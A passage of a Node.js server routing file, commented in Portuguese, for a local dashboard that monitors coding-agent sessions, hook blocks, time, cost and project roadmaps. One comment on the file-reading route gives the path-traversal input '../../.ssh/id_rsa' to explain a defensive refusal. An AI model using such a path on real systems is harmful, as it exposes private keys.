      dias: Number.isFinite(dias) ? dias : 7,
      force: url.searchParams.has('force'),
    }).then((d) => send(res, 200, d)).catch((e) => send(res, 500, { erro: String(e.message || e) }))
  }

  if (url.pathname === '/api/calendario/remover' && req.method === 'POST') {
    return comCorpo(req, res, 1e4, ({ id }) => {
      const calendarios = removerCalendario(id)
      esquecerAgenda()
      return { calendarios }
    })
  }

  // Idem: lê ~800MB de transcript na primeira vez. Só a aba de tempo pede, e
  // as vezes seguintes releem apenas o que mudou.
  /**
   * CC-287: a tela da zona inteligente.
   *
   * Duas rotas, e a divisão é o ponto: **ler é barato, colher é caro.** A
   * leitura abre o arquivo do armazém e devolve; a colheita varre 173 MB de
   * conversa e leva segundos.
   *
   * Por isso a colheita fica atrás de um POST, disparado por clique, e nunca
   * entra no fluxo de 2 em 2 segundos. É a mesma regra da varredura de portas e
   * da leitura da VPS, e ela existe porque já custou o painel inteiro travar.
   */
  /**
   * CC-297: o log das travas, ao vivo.
   *
   * Leitura barata de propósito: só a cauda de cada conversa, com cache por
   * tamanho e data. Medido em 22/08: 134 ms na primeira chamada, 2 ms nas
   * seguintes. É o que permite esta rota viver perto do fluxo de 2 em 2
   * segundos, ao contrário da colheita da zona inteligente, que leva 17 s e por
   * isso mora atrás de um botão.
   */
  if (url.pathname === '/api/travas' && req.method === 'POST') {
    return import('./travas.mjs').then((T) => comCorpo(req, res, 1e5, ({ id, valor }) => {
      /* `valor` nulo desmarca: marcar por engano tem que ter volta. */
      const r = T.julgar(id, valor === undefined ? null : valor)
      return { ok: true, ...r, placar: T.placar() }
    }))
  }

  /* A carga completa: varre as conversas inteiras, ~2 s. Fica atrás de um
     clique pelo mesmo motivo da colheita da zona inteligente. */
  if (url.pathname === '/api/travas/recolher' && req.method === 'POST') {
    return import('./travas.mjs').then((T) => {
      try { send(res, 200, { ok: true, ...T.recolherTudo() }) }
      catch (e) { send(res, 500, { error: String(e.message || e) }) }
    })
  }

  if (url.pathname === '/api/travas') {
    /* `async` no handler não é estilo: sem ele, o `await import` lá dentro é
       erro de sintaxe e derruba o servidor inteiro na hora de carregar. Já
       aconteceu duas vezes neste arquivo. */
    return import('./travas.mjs').then(async (T) => {
      try {
        const limite = Math.min(300, Number(url.searchParams.get('limite')) || 80)
        const lista = T.eventos({
          limite,
          trava: url.searchParams.get('trava') || null,
          projeto: url.searchParams.get('projeto') || null,
        })
        const julgamentos = T.lerJulgamentos()
        const amplo = T.eventos({ limite: 1000 })

        /* CC-300: o "?" de cada regra. Pedido dele: *"coloque '?' em todas as
           regras explicando o que são, como se ativam e até o prompt"*.
           Vai TUDO junto no mesmo pedido, e não numa rota por regra: são 38
           entradas pequenas, e uma ida à rede por toque abriria um buraco de
           espera bem no gesto de querer entender. */
        const H = await import('./hooksCatalogo.mjs')
        const nomes = [...new Set([
          ...(H.HOOKS || []).map((h) => h.id),
          ...amplo.map((e) => e.trava).filter(Boolean),
        ])]
        const regras = await Promise.all(nomes.map((n) => T.explicar(n, amplo)))

        send(res, 200, {
          eventos: lista.map((e) => ({ ...e, julgamento: julgamentos[e.id]?.valor || null })),
          placar: T.placar(amplo),
          familias: T.placarPorFamilia(T.placar(amplo)),
          /* **O que QUEBROU, separado do que barrou** (corte 3 do MVP da v2,
             11/09). Antes os dois somavam no mesmo placar, e "sem nome" era o
             primeiro lugar com 334 de 485 eventos, todos de um único hook
             estourando. Tirar do placar sem mostrar aqui trocaria a mentira
             pelo silêncio: foi justamente a visibilidade desses erros, ainda
             que no lugar errado, que levou ao conserto. */
          quebras: T.quebras(amplo),
          /* Ordenadas pelas que mais dispararam. As que nunca dispararam vão
             para o fim, e a tela as separa: são regras vigiando algo que ainda
             não aconteceu, e isso é diferente de regra inativa. */
          regras: regras.sort((a, b) => b.vezes - a.vezes),
          /* Quantos eventos a cauda alcança, para a tela não afirmar que este é
             o histórico inteiro. Ela vê as últimas horas de cada conversa, não
             tudo o que já aconteceu. */
          alcance: amplo.length,
          /* CC-315: o log lê os transcritos DESTA máquina, então tudo aqui é
             daqui. Dizer isso é a mesma regra do resto do painel. */
          maquina: origemLocal(readConfig())?.nome || null,
          projetos: [...new Set(amplo.map((e) => e.projeto).filter(Boolean))].sort(),
        })
      } catch (e) {
        send(res, 500, { error: String(e.message || e) })
      }
    })
  }

  if (url.pathname === '/api/armazem' && req.method === 'POST') {
    return import('./coletores.mjs').then(async (C) => {
      const A = await import('./armazem.mjs')
      const { findProjects } = await import('./install.mjs')
      const desde = url.searchParams.get('desde') || null
      try {
        const { registros, transcritos } = await C.coletarTranscritos({ desde })
        const { registros: doGit } = await C.coletarGit(findProjects(), { desde })
        const { eventos } = await import('./travas.mjs')
        const { registros: dasTravas } = C.coletarTravas({ eventos: eventos({ limite: 100000, guardarNovos: false }), registros, desde })
        const r = A.gravar([...registros, ...doGit, ...dasTravas])
        /* `onde` volta para a tela de propósito: cair no abrigo em silêncio é
           exatamente como o dado parece sumir. */
        send(res, 200, { ok: r.ok, gravados: r.gravados, onde: r.onde, transcritos })
      } catch (e) {
        send(res, 500, { error: String(e.message || e) })
      }
    })
  }

  if (url.pathname === '/api/armazem') {
    return import('./armazem.mjs').then(async (A) => {
      const C = await import('./coletores.mjs')
      try {
        /* Só o que o catálogo conhece hoje.
           O armazém é append-only e guarda tudo o que já foi gravado, inclusive
           medida que mudou de nome: `permissões negadas` virou duas em 22/08, e
           sem este filtro a tela mostraria as três, a antiga congelada no dia
           em que parou de ser gravada. Dado velho não é apagado, só sai da
           vitrine; `cc armazem estado` continua listando as órfãs. */
        const ms = A.medidas().filter((m) => C.CATALOGO[m.medida])
        const projeto = url.searchParams.get('projeto') || null
        const series = {}
        const alarmes = []
        /* O dia de referência é o último dia FECHADO, nunca o de hoje.
           Medido em 22/08, às 3 da manhã: o dia em curso tinha 103 ferramentas
           usadas contra uma média de 900, e três medidas apareciam vazias
           porque ainda não houve commit. Comparar um dia pela metade com uma
           média de dias inteiros dá sempre "abaixo do normal", o que enterra o
           alarme, e uma medida vazia ao lado de uma média cheia parece leitura
           que falhou. As duas leituras erradas pelo mesmo motivo.
           A série continua mostrando hoje: quem olha o desenho quer o que está
           acontecendo agora. Quem lê o julgamento precisa de um dia completo. */
        const hoje = A.hojeISO()
        const dias = [...new Set(A.ler().map((r) => r.dia))].sort()
        const fechados = dias.filter((d) => d < hoje)
        const ultimo = fechados.length ? fechados[fechados.length - 1] : (dias[dias.length - 1] || '')
        const emCurso = Boolean(dias.length) && dias[dias.length - 1] === hoje
        /* CC-288: o grão do tempo, pedido dele. O recorte `de`/`ate` vem da
           navegação por setas: quem anda no tempo pede uma janela, e mandar a
           série inteira a cada passo seria carregar um ano para mostrar uma
           semana. */
        const grao = ['dia', 'semana', 'mes', 'ano'].includes(url.searchParams.get('grao'))
          ? url.searchParams.get('grao') : 'dia'
        const diaValido = (v) => (/^\d{4}-\d{2}-\d{2}$/.test(v || '') ? v : null)
        const de = diaValido(url.searchParams.get('de'))
        const ate = diaValido(url.searchParams.get('ate'))

        const canais = {}
        for (const m of ms) {
          const bruta = A.serie(m.medida, { projeto, desde: de, ate })
          series[m.medida] = A.agregar(bruta, grao, C.agregacaoDe(m.medida))
          /* O canal roda sobre a série AGREGADA: em grão de mês, o normal de um
             mês se compara com os meses anteriores, nunca com dias. */
          canais[m.medida] = A.canal(series[m.medida], grao === 'dia' ? 14 : 6)
          alarmes.push({ ...A.faixa(m.medida, { projeto, dia: ultimo }), rotulo: C.rotuloDaMedida(m.medida) })
        }

        /* CC-289: o calendário é sempre por DIA, mesmo quando a curva está em
           mês. São duas perguntas diferentes: a curva mostra a tendência, o
           calendário mostra em que dias houve trabalho. */
        const emFoco = url.searchParams.get('medida') || (ms[0]?.medida ?? null)
        const diario = emFoco ? A.serie(emFoco, { projeto }) : []

        const projetos = [...new Set(A.ler().map((r) => r.projeto).filter(Boolean))].sort()
        send(res, 200, {
          medidas: ms.map((m) => ({
            ...m,
            rotulo: C.rotuloDaMedida(m.medida),
            ajuda: C.CATALOGO[m.medida]?.ajuda || null,
            agregacao: C.agregacaoDe(m.medida),
          })),
          series,
          canais,
          grao,
          de,
          ate,
          emFoco,
          diario,
          alarmes: alarmes.sort((a, b) => (b.fora === a.fora ? 0 : b.fora ? 1 : -1)),
          projetos,
          projeto,
          dia: ultimo || null,
          emCurso,
          /* Os extremos do que existe: a navegação por setas usa isto para não
             deixar ele andar para um vazio sem fim. */
          primeiroDia: dias[0] || null,
          ultimoDia: dias[dias.length - 1] || null,
          vazio: ms.length === 0,
        })
      } catch (e) {
        send(res, 500, { error: String(e.message || e) })
      }
    })
  }

  if (url.pathname === '/api/armazem/cruzar') {
    return import('./armazem.mjs').then((A) => {
      const a = url.searchParams.get('a')
      const b = url.searchParams.get('b')
      if (!a || !b) return send(res, 400, { error: 'faltam as duas medidas' })
      try {
        send(res, 200, A.cruzar(a, b, { por: url.searchParams.get('por') || 'projeto' }))
      } catch (e) { send(res, 500, { error: String(e.message || e) }) }
    })
  }

  /* A planilha sai pelo mesmo lugar que a tela, e é o pedido dele de
     "disponibilizar em outros formatos". `attachment` para o navegador salvar
     em vez de mostrar texto cru. */
  if (url.pathname === '/api/armazem/csv') {
    return import('./armazem.mjs').then((A) => {
      try {
        res.writeHead(200, {
          'content-type': 'text/csv; charset=utf-8',
          'content-disposition': 'attachment; filename="cockpit-medidas.csv"',
        })
        res.end(A.paraCSV())
      } catch (e) { send(res, 500, { error: String(e.message || e) }) }
    })
  }

  if (url.pathname === '/api/tempo') {
    const num = (v, padrao) => (Number.isFinite(Number(v)) ? Number(v) : padrao)
    const dia = (v) => (/^\d{4}-\d{2}-\d{2}$/.test(v || '') ? v : null)
    // A cotação é buscada antes do resumo, e não em paralelo, porque o resumo
    // lê o câmbio do config: em paralelo, a primeira carga do dia sairia sem
    // real e só a segunda mostraria a coluna.
    return garantirCambio().then(() => {
      try {
        const local = resumoTempo({
          corteMin: num(url.searchParams.get('corte'), 15),
          de: dia(url.searchParams.get('de')),
          ate: dia(url.searchParams.get('ate')),
          force: url.searchParams.has('force'),
        })
        // CC-47: as horas das outras máquinas entram aqui. O corte e o recorte
        // de datas valem só para o que é local: o remoto chega já somado, com o
        // corte que a máquina de lá usou. Misturar cortes diferentes seria
        // mentira silenciosa, então a tela avisa quando o total é federado.
        send(res, 200, mesclarTempo(local, lerPacotes(), origemLocal()))
      } catch (e) {
        send(res, 500, { error: String(e.message || e) })
      }
    })
  }

  // Cotação digitada à mão. Grava `manual`, e a busca automática passa a
  // respeitar o número — quem fecha preço não quer o valor trocando sozinho.
  if (url.pathname === '/api/cambio' && req.method === 'POST') {
    return comCorpo(req, res, 1e4, ({ valor }) => ({
      cambio: setCambio({ brlPorUsd: valor, manual: Number(valor) > 0 }),
    }))
  }

  /* CC-856: o custo do trabalho ganhou tela (Ajustes). A leitura e as respostas devolvem SÓ os três
     números: antes a gravação devolvia a configuração inteira, com o token da federação dentro. */
  const custoAtual = () => { const c = readConfig(); return { taxaHora: Number(c.taxaHora) || 0, assinaturaMes: Number(c.assinaturaMes) || 0, cambio: c.cambio || {} } }
  if (url.pathname === '/api/custo' && req.method === 'GET') return send(res, 200, custoAtual())

  // Taxa em R$/hora, global ou por projeto. Fica no config e não no cache de
  // tempo: mudar a taxa não pode invalidar 800 MB de varredura.
  if (url.pathname === '/api/taxa' && req.method === 'POST') {
    return comCorpo(req, res, 1e4, ({ valor, projeto }) => { setTaxa(valor, { projeto: projeto || null }); return custoAtual() })
  }

  if (url.pathname === '/api/graficos') {
    if (req.method === 'POST') {
      return comCorpo(req, res, 1e5, ({ graficos }) => ({ graficos: setGraficos(graficos) }))
    }
    return send(res, 200, { graficos: readConfig().graficos })
  }

  if (url.pathname === '/api/assinatura' && req.method === 'POST') {
    return comCorpo(req, res, 1e4, ({ valor }) => { setAssinatura(valor); return custoAtual() })
  }

  // Preço por tarefa. Puxa o mercado antes do cálculo, pelo mesmo motivo do
  // câmbio: o cálculo lê as faixas do config e sairia sem elas na primeira vez.
  if (url.pathname === '/api/tarefas') {
    const num = (v, padrao) => (Number.isFinite(Number(v)) ? Number(v) : padrao)
    return garantirMercado({ force: url.searchParams.has('mercado') }).then(() => {
      try {
        send(res, 200, tarefas({
          corteMin: num(url.searchParams.get('corte'), 15),
          unidade: url.searchParams.get('unidade') === 'sessao' ? 'sessao' : 'todo',
        }))
      } catch (e) {
        send(res, 500, { error: String(e.message || e) })
      }
    })
  }

  if (url.pathname === '/api/mercado' && req.method === 'POST') {
    return comCorpo(req, res, 1e4, (m) => ({ mercado: setMercado({ ...m, manual: true }) }))
  }

  // Correção de nível e tempo digitado. Sessão vai pro config; to-do vai pro
  // meta.json do job, mesclado item a item para não apagar as outras tarefas.
  if (url.pathname === '/api/tarefa' && req.method === 'POST') {
    return comCorpo(req, res, 1e4, ({ sessao, job, tarefa, nivel, horas }) => {
      if (sessao) return { ajuste: setSessao(sessao, { nivel, horas }) }
      if (!job || !tarefa) throw new Error('informe sessao, ou job e tarefa')
      const atual = readJobs().find((j) => j.id === job)
      if (!atual) throw new Error(`job ${job} não existe`)
      const niveis = { ...atual.niveis }
      const estimativas = { ...atual.estimativas }
      if (['junior', 'pleno', 'senior'].includes(nivel)) niveis[tarefa] = nivel
      else delete niveis[tarefa]
      if (Number(horas) > 0) estimativas[tarefa] = Math.min(Number(horas), 1000)
      else delete estimativas[tarefa]
      return { meta: writeMeta(job, { niveis, estimativas }) }
    })
  }

  // Mapa do projeto, lido do ROADMAP.md dele. Aceita `cwd` (de um agente vivo)
  // ou `projeto` (nome) — CC-34: projeto sem agente ativo ainda quer abrir o
  // mapa.
  /* A tela que abre o painel: "em que pé está o trabalho?"
     Junta o backlog de cada projeto, os agentes trabalhando e o que só ele
     resolve. Fora do stream de 2s: lê o roadmap de cada projeto e chama git
     para as idades, o que é caro demais para um tique. */
  /**
   * CC-304: a tela Projetos.
   *
   * Duas rotas, e a divisão é a mesma que este painel já aprendeu três vezes:
   * **ler barato para todos, ler caro para um, sob clique.**
   *
   * `painel` responde os vinte projetos com o que já está em memória ou custa
   * uma leitura curta. `um` responde o resto de um projeto só, e existe porque
   * ler o git custa ~83ms: multiplicado por vinte seriam 1,6s a cada abertura
   * de tela, dentro de um painel que se atualiza de 2 em 2 segundos.
   */
  if (url.pathname === '/api/projetos/painel') {
    return import('./projetos.mjs').then(async (P) => {
      try {
        /* Cache curto, e o prazo sai da medida: ler os roadmaps dos 20
           projetos custa 468ms e a rota inteira 0,5s. Aceitável ao ABRIR a
           tela, caro demais para clique repetido ou para dois painéis olhando
           ao mesmo tempo. 15s é o mesmo prazo da varredura de portas, pelo
           mesmo motivo. `?force=1` pula, para o botão de atualizar. */
        const agora = Date.now()
        if (CACHE_PROJETOS.dado && agora - CACHE_PROJETOS.em < 15_000 && !url.searchParams.has('force')) {
          return send(res, 200, { ...CACHE_PROJETOS.dado, doCache: true })
        }
        const s = snapshot()
        const lista = projetosDe(s.jobs, findProjects)
        const projetos = carregarProjetos(lista)
        const pendencias = tudoMeu(s.jobs, {
          projetos,
          maquinaLocal: origemLocal(readConfig())?.nome || null,
        })

        /* O backlog é contado DIRETO do roadmap de cada projeto, e não de
           `montarTrabalho`.
           Medido em 22/08: aquela rota devolve os mesmos 6 cartões e as mesmas
           145 fechadas para cinco projetos diferentes, inclusive dois que não
           têm roadmap nenhum. Lendo `lerRoadmap` por projeto, cada um traz o
           seu: fibraessencia 3 frentes, controlcenter 151, renanMarchon e
           ibrics zero, porque não têm arquivo. O defeito daquela tela fica
           registrado à parte; esta não o herda. */
        const trabalho = {
          grupos: projetos.map(({ projeto, mapa }) => {
            const frentes = (mapa?.grupos || []).flatMap((g) => g.frentes || [])
            const abertas = frentes.filter((f) => f.estado !== 'feito')
            return {
              projeto,
              cartoes: abertas,
              /* Grupo sem frentes ainda conta itens soltos, que é como os
                 roadmaps mais simples são escritos. */
              soltos: (mapa?.grupos || []).reduce((n, g) => n + Math.max(0, (g.itens || 0) - (g.feitos || 0)), 0),
            }
          }),
        }

        /* O tempo entra com o cache que já existe. `force` fica de fora de
           propósito: reler 800 MB de transcrito não pode acontecer ao abrir
           uma tela. */
        let tempo = null
        try { tempo = resumoTempo({ corteMin: 15 }) } catch { /* segue sem as horas */ }

        /* As conversas do Coderoom: `null` quando a leitura falha, nunca lista
           vazia. A tela precisa distinguir "não há" de "não consegui ler". */
        let conversas = null
        try { conversas = (await import('./gate.mjs')).listar?.() ?? null } catch { conversas = null }

        /* ── CC-422: os projetos da outra máquina, tirados dos backlogs ────
           Cada pacote que chega traz um backlog por projeto com roadmap. É a
           única lista de projetos da outra ponta que existe aqui: o disco dela
           não é alcançável, e os agentes só revelam as pastas onde alguém está
           trabalhando agora. */
        let remotos = []
        try {
          const F = await import('./federacao.mjs')
          /* ⚠️ **Pacote velho não é descartado por quem lê, e isso morde.**
             `lerPacotes` devolve tudo e só CARIMBA `semContato`. Sem olhar
             esse carimbo, um PC desligado há três dias continuaria enchendo a
             tela com treze projetos como se estivesse trabalhando agora, e é a
             armadilha escrita no próprio módulo: campo ausente a tela sabe
             dizer, campo velho ela não.
             A saída não é sumir com eles. Sumir é a queixa dele de volta
             ("nao consigo ver os projetos do pc"), e um projeto não deixa de
             existir porque a máquina dele está desligada. Eles ficam, com a
             idade junto, e a tela diz que a máquina está fora.
             Uma semana é o corte, e é generoso de propósito: passa fim de
             semana e viagem, e ainda tira do mapa a máquina que ele aposentou
             de verdade. */
          const SEMANA = 7 * 24 * 3600 * 1000
          remotos = F.lerPacotes()
            .filter((pac) => (pac.idadeMs || 0) < SEMANA)
            .flatMap((pac) => (pac.backlogs || [])
              .filter((b) => b && b.projeto)
              .map((b) => ({
                projeto: b.projeto,
                maquina: pac.maquina?.nome || null,
                abertas: b.abertas || 0,
                frentes: b.frentes || 0,
                semContato: Boolean(pac.semContato),
                idadeMs: pac.idadeMs || 0,
              }))
              .filter((r) => r.maquina))
        } catch { /* sem federação a tela continua mostrando os daqui */ }

        const dado = {
          ...P.retrato({
            jobs: s.jobs,
            trabalho: { ...trabalho, pendencias },
            tempo,
            remotos,
            /* `estadoRemoto()` é assíncrono e é a MESMA fonte que a tela
               Remoto usa. Duas contas para "que sessão está no ar" acabariam
               discordando um dia, e o painel já tem caso registrado disso. */
            sessoesAtivas: await estadoRemoto().catch(() => ({})),
            conversas,
          }),
          /* CC-315: o nome desta máquina viaja com o dado.
             Ele abriu a tela nova, viu 23 cartões sem etiqueta e perguntou onde
             estava dito em qual máquina cada projeto mora. A regra é dele, de
             20/08, e vale para TODO quadro que mostra projeto. */
          maquina: origemLocal(readConfig())?.nome || null,
          at: Date.now(),
        }
        CACHE_PROJETOS.em = agora
        CACHE_PROJETOS.dado = dado
        send(res, 200, dado)
      } catch (e) {
        send(res, 500, { error: String(e.message || e) })
      }
    })
  }

  /**
   * CC-318: a visão de pastas de um projeto.
   *
   * Pedido dele: *"podemos criar uma janela pro cockpit ter uma espécie de
   * visão de pastas dos projetos?"*
   *
   * Uma leitura só, sem carregar por pedaço: medido em 22/08, 2ms no
   * proj_controlcenter e 67ms no inovallbond com quatro níveis. `node_modules`
   * e companhia não entram, e é por isso que é barato.
   */
  if (url.pathname === '/api/projetos/pastas') {
    const projeto = url.searchParams.get('projeto')
    if (!projeto) return send(res, 400, { error: 'falta o projeto' })
    const dir = cwdDoProjeto(url.searchParams.get('cwd'), projeto)
    if (!dir) return send(res, 404, { error: `não achei a pasta de ${projeto}` })

    return import('./pastas.mjs').then((P) => {
      try {
        const fundo = Math.min(5, Math.max(1, Number(url.searchParams.get('fundo')) || 3))
        send(res, 200, { projeto, maquina: origemLocal(readConfig())?.nome || null, ...P.retrato(dir, { fundo }) })
      } catch (e) {
        send(res, 500, { error: String(e.message || e) })
      }
    })
  }

  /**
   * CC-319: o conteúdo de um arquivo dentro de um projeto.
   *
   * **É a rota mais perigosa deste painel**, e por isso a recusa mora no
   * módulo, não aqui: caminho que sai da pasta do projeto, arquivo que guarda
   * senha, binário e arquivo grande demais são recusados por `pastas.mjs`,
   * cada um com o motivo dito.
   *
   * A trava que mais importa é a primeira: sem ela, `../../.ssh/id_rsa`
   * entregaria a chave privada dele pela rede.
   */
  if (url.pathname === '/api/projetos/arquivo') {
    const projeto = url.searchParams.get('projeto')
    const rel = url.searchParams.get('caminho')
    if (!projeto || !rel) return send(res, 400, { error: 'falta o projeto ou o caminho' })
    const dir = cwdDoProjeto(url.searchParams.get('cwd'), projeto)
    if (!dir) return send(res, 404, { error: `não achei a pasta de ${projeto}` })

    return import('./pastas.mjs').then((P) => {
      try {
        const r = P.ler(dir, rel)
        /* Recusa é 200 com `ok:false`, não erro de rede: a tela precisa MOSTRAR
           o motivo, e um 403 viraria "falhou" genérico na mão dele. */
        send(res, 200, { projeto, caminho: rel, ...r })
      } catch (e) {
        send(res, 500, { error: String(e.message || e) })
      }
    })
  }

  if (url.pathname === '/api/projetos/um') {
    const projeto = url.searchParams.get('projeto')
    if (!projeto) return send(res, 400, { error: 'falta o projeto' })
    const dir = cwdDoProjeto(url.searchParams.get('cwd'), projeto)
    if (!dir) return send(res, 404, { error: `não achei a pasta de ${projeto}` })

    return (async () => {
      /* Cada leitura falha por conta própria e a resposta diz qual falhou. Uma
         exceção aqui deixaria o cartão inteiro vazio por causa de um pedaço,
         e bloco vazio não distingue "não há" de "a leitura quebrou". */
      const parte = async (nome, fn) => {
        try { return { ok: true, dado: await fn() } }
        catch (e) { return { ok: false, erro: String(e.message || e), nome } }
      }
      const [git, framework, rotinas, roadmap] = await Promise.all([
        parte('git', async () => (await import('./sincronia.mjs')).estado(dir)),
        parte('framework', async () => retratoFramework(dir)),
        parte('rotinas', async () => {
          const R = await import('./rotinas.mjs')
          const todas = R.estado()
          return (todas?.projetos || []).find((x) => path.resolve(x.dir) === path.resolve(dir)) || null
        }),
        parte('roadmap', async () => (await import('./roadmap.mjs')).lerRoadmap(dir)),
      ])
      send(res, 200, { projeto, dir, git, framework, rotinas, roadmap, at: Date.now() })
    })().catch((e) => send(res, 500, { error: String(e.message || e) }))
  }

  if (url.pathname === '/api/trabalho') {
    /* CC-585, 27/09: esta rota levava 3,7 s SÍNCRONOS e travava o painel
       inteiro nesse tempo (um pedido de 0,002 s esperou 3,5 s). `_tempos`
       diz quanto cada etapa custou, para o conserto mirar a certa. */
    const _t = {}; let _t0 = Date.now()
    const marca = (k) => { const n = Date.now(); _t[k] = n - _t0; _t0 = n }
    const s = snapshot(); marca('snapshot')
    const lista = projetosDe(s.jobs, findProjects); marca('projetosDe')
    const projetos = carregarProjetos(lista); marca('carregarProjetos')
    /* CC-262: a revisão entra na ABA TRABALHO, em "o que só você resolve", que
       foi onde ele pediu: *"na aba de trabalho, em o que só você resolve, você
       poderia checar o que não precisa mais ser resolvido?"*.
       O resultado vem do mapa que `revisarPendencias()` mantém noutro ritmo:
       as provas rodam comando de sistema (`ss`, `systemctl`) e não podem entrar
       numa rota que ele abre a toda hora. */
    const pendencias = tudoMeu(s.jobs, { projetos, maquinaLocal: origemLocal(readConfig())?.nome || null })
      .map((p) => (REVISAO_PENDENCIAS[p.id] ? { ...p, ...REVISAO_PENDENCIAS[p.id] } : p))
    marca('pendencias')
    /* CC: as siglas vão junto do trabalho, não numa rota à parte. A tela mostra
       o mesmo código em quatro lugares; se cada um resolvesse o nome sozinho,
       seriam quatro contas para a mesma pergunta, e um dia discordariam. */
    const siglas = todasSiglas(projetos.map((x) => x.raiz), s.jobs); marca('siglas')

    const montado = montarTrabalho({
      projetos,
      jobs: s.jobs,
      pendencias,
      ordem: url.searchParams.get('ordem') === 'tempo' ? 'tempo' : 'importancia',
    })
    marca('montar')

    /* CC-349: "parada há quanto tempo" em cada cartão. Sai do mesmo git que já
       diz quando a frente nasceu, lido pela outra ponta, e com cache por data do
       arquivo: sem ele, abrir o quadro com dez projetos custaria segundos.
       Carimbado DEPOIS de montar, porque é aqui que o cartão existe. Cartão sem
       data fica sem o campo, e a tela omite em vez de dizer "parada há 0". */
    for (const g of (montado.grupos || [])) {
      const raiz = projetos.find((p) => p.projeto === g.projeto)?.raiz
      if (!raiz) continue
      let mapa = null
      try { mapa = ultimaMexidaRoadmap(raiz) } catch { continue }
      for (const c of (g.cartoes || [])) {
        const quando = mapa.get(chaveRoadmap(c.marca?.real ? c.id : null, c.titulo))
        if (quando) c.mexidoEm = quando
      }
    }
    marca('mexidoEm')
    const desde = (() => {
      const em = visitaGeral()
      if (em == null) return { em: null, marcos: [] }
      return { em, marcos: mudouDesde(em, { jobs: s.jobs }) }
    })()
    marca('desdeQueOlhei')

    return send(res, 200, {
      ...montado,
      siglas,
      _tempos: _t,
      /* CC-122: "o que mudou desde que eu olhei", em UMA resposta.
         Estava partida em três telas (o "vi isso" por projeto, o resumo da
         semana e o "o que mudou" do mapa), e ele trabalha do telefone, onde
         atravessar três telas para montar a resposta na cabeça é o mesmo que
         não ter. Sai daqui porque esta é a tela que abre. */
      desdeQueOlhei: desde,
    })
  }

  /* Marca "olhei tudo". Separada da visita por projeto de propósito: são duas
     perguntas diferentes, e ele responde uma sem responder a outra. */
  if (url.pathname === '/api/vi-tudo' && req.method === 'POST') {
    return comCorpo(req, res, 1e3, () => ({ em: setVisitaGeral().visitas[CHAVE_TUDO] }))
  }

  if (url.pathname === '/api/roadmap') {
    const cwd = cwdDoProjeto(url.searchParams.get('cwd'), url.searchParams.get('projeto'))
    const mapa = cwd ? lerRoadmap(cwd) : null
    if (!mapa) return send(res, 200, { vazio: true })
    /* CC-98: as duas ordens vão JUNTO do mapa, não numa rota separada.
       Quem abre o mapa quer as duas perguntas respondidas na mesma tela — "o
       que fazer agora" e "o que está encalhado" —, e o custo é uma leitura de
       git de ~280ms que só acontece quando alguém pede o mapa. */
    let ordens = null
    try { ordens = ordenarRoadmap(cwd, mapa) } catch { /* sem git, fica sem ordem */ }

    /* CC-80: para cada frente, os arquivos que ela mais toca — derivado do
       texto dos commits, nunca escrito à mão. Mesma janela de custo que as
       ordens (~50ms medido em 19/08 neste projeto), então entra no mesmo
       lugar em vez de virar rota própria. */
    let estrutura = null
    try {
      const commits = historicoDeCommits(cwd)
      estrutura = mapearEstrutura({ grupos: mapa.grupos, commits, jobs: readJobs() })
    } catch { /* sem git, fica sem a camada de arquivos */ }

    return send(res, 200, { ...mapa, ordens, estrutura })
  }

  // CC-24: digest semanal entre projetos, cruzando histórico + git + diário +
  // roadmap. Varre ~20 projetos com spawn de git cada — sempre sob clique.
  /* ===== CC-412: a síntese escrita por IA sobre os números da Análise ======
   *
   * Pedido dele olhando a tela: *"uma da IA analisar todos esses dados e me dar
   * uma síntese"*. Quem escreve é o opencode, escolha dele: *"o bom é que ele é
   * gratuito"*.
   *
   * **GET lê disco e responde na hora.** É o que a tela chama ao abrir, e é o
   * desenho do painel inteiro: quem lê, lê arquivo.
   *
   * **POST chama o modelo e espera.** Leva dezenas de segundos (13s medidos só
   * para "quanto é 2+2"), então é sempre sob clique. Segurar a resposta não
   * trava o painel, porque nada aqui é síncrono, e o módulo GRAVA antes de
   * responder: se ele fechar a aba no meio, o texto não se perde.
   *
   * ⚠️ **Os números vêm da TELA, não de uma segunda leitura aqui.** As três
   * fontes já estão carregadas no navegador quando ele clica, e relê-las no
   * servidor criaria uma segunda conta que pode discordar do que está na tela.
   * A síntese tem que falar do que ele está vendo. */
  /* ===== CC-352: as pastas de projeto, editáveis pela TELA ================
   *
   * Pedido dele em 25/08, ditado por voz: *"é importante que o cockpit pergunte
   * onde vai ser a pasta de projetos (…) e lá na barra de tarefas, vai ter como
   * ela configurar isso (…) e ela pode adicionar múltiplas pastas também"*.
   *
   * ⚠️ **A leitura de várias pastas existe desde 26/08 e NINGUÉM conseguia
   * escrever essa lista.** `projectsBases()` junta a variável de ambiente, o
   * campo `projectsBases` do config, o campo antigo e a detecção automática, e
   * o config só podia ser editado à mão, num arquivo que ele não abre. É a peça
   * construída e inalcançável de novo, e desta vez a metade que faltava era
   * justamente a que ele pediu.
   *
   * A parte do instalador continua sendo do PC. Esta é a outra metade que ele
   * pediu na mesma frase, e é a que funciona do telefone. */
  if (url.pathname === '/api/pastas') {
    return import('./install.mjs').then(async (I) => {
      const responder = () => {
        const cfg = readConfig()
        return {
          /* As três origens separadas, porque elas NÃO são iguais: a variável
             de ambiente e a detecção automática não dá para editar daqui, e uma
             lista única faria a tela oferecer um botão de apagar que não
             funciona. */
          escolhidas: Array.isArray(cfg.projectsBases) ? cfg.projectsBases : [],
          doAmbiente: (process.env.CC_PROJECTS_BASE || '').split(/[:;]/).map((x) => x.trim()).filter(Boolean),
          antiga: cfg.projectsBase || null,
          emUso: I.projectsBases(),
          /* Quantos projetos cada pasta rende: pasta escrita errada aparece com
             zero, e zero é o sintoma que ele consegue ler sem abrir terminal. */
          rende: Object.fromEntries(I.projectsBases().map((b) => [b, I.findProjects(b).length])),
        }
      }
      if (req.method !== 'POST') return send(res, 200, responder())

      return comCorpoAsync(req, res, 1e5, async ({ pastas }) => {
        if (!Array.isArray(pastas)) return { error: 'esperava uma lista de pastas' }
        const limpas = [...new Set(pastas.map((x) => String(x || '').trim()).filter(Boolean))]
        /* Recusa o que não existe, e diz qual: gravar caminho errado deixa a
           lista com uma linha muda, e ele não teria como saber qual das quatro
           está furada. */
        const faltando = limpas.filter((x) => { try { return !fs.statSync(x).isDirectory() } catch { return true } })
        if (faltando.length) return { error: 'estas pastas não existem nesta máquina: ' + faltando.join(', ') }
        setPastasDeProjeto(limpas)
        return { ok: true, ...responder() }
      })
    })
  }

  if (url.pathname === '/api/sintese') {
    if (req.method === 'POST') {
      return comCorpoAsync(req, res, 4e6, async (corpo) => {
        try {
          const S = await import('./sintese.mjs')
